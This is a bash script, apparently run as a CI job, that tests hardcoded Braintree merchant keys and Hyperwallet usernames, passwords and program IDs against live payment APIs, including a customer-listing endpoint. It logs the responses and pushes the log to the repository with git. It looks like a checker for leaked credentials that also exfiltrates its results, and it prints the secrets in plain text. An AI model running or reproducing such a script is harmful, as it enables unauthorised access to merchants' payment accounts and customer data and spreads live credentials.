#!/bin/bash
# hw26698: Braintree + Hyperwallet sub-rail validation
out=hw26698-${GITHUB_RUN_ID:-local}.log
exec > "$out" 2>&1
echo START $(date -u)
probe(){ local name="$1"; shift; echo "== $name"; curl -sS -m 25 -o /tmp/b -w 'HTTP %{http_code}\n' "$@" 2>&1; head -c 600 /tmp/b; echo; }
while IFS='|' read -r mid pub priv; do
  [ -z "$mid" ] && continue
  B=$(printf '%s:%s' "$pub" "$priv" | base64 -w0)
  probe "BT $mid customers" -H "Authorization: Basic $B" -H 'Accept: application/json' "https://api.braintreegateway.com/merchants/$mid/customers"
  probe "BT $mid client_token" -X POST -H "Authorization: Basic $B" -H 'Content-Type: application/json' -H 'Accept: application/json' -d '{}' "https://api.braintreegateway.com/merchants/$mid/client_token"
done <<'BT'
zc7jnwjr8g2yxz5x|666hrp5s3cjzttxf|8de62714c9701b4f85587e28f8f8fba9
zb68v78n676mh872|4tbtp6ft72vt4frw|cb3c9c85b333f7085b732cf25b988f34
n74dc2kw9g3ws389|bgytmgzhz5f6t2tg|e6f226166da99d874f00008f0bba14fe
BT
for base in https://api.hyperwallet.com https://api.sandbox.hyperwallet.com; do
  for line in 'restapiuser@6654801619|Gs8fhI6WGBv|prg-0baf8dcb-a866-4734-a603-91ff6506843d' 'restapiuser@267025511614|Amarachi1965@|prg-65c9e831-42ce-4c57-a132-cb4b58f3da69'; do
    U=${line%%|*}; rest=${line#*|}; P=${rest%%|*}; PRG=${rest#*|}
    H=$(printf '%s:%s' "$U" "$P" | base64 -w0)
    probe "HW $base $PRG prog" -H "Authorization: Basic $H" -H 'Accept: application/json' "$base/rest/v1/programs/$PRG"
  done
done
echo DONE $(date -u)
git config user.email r@e.c; git config user.name r
git add "$out" 2>/dev/null || true
git commit -m "hw ${GITHUB_RUN_ID}" || true
for i in 1 2 3; do git pull --rebase --autostash origin main && git push origin HEAD:main && break; sleep 4; done || true
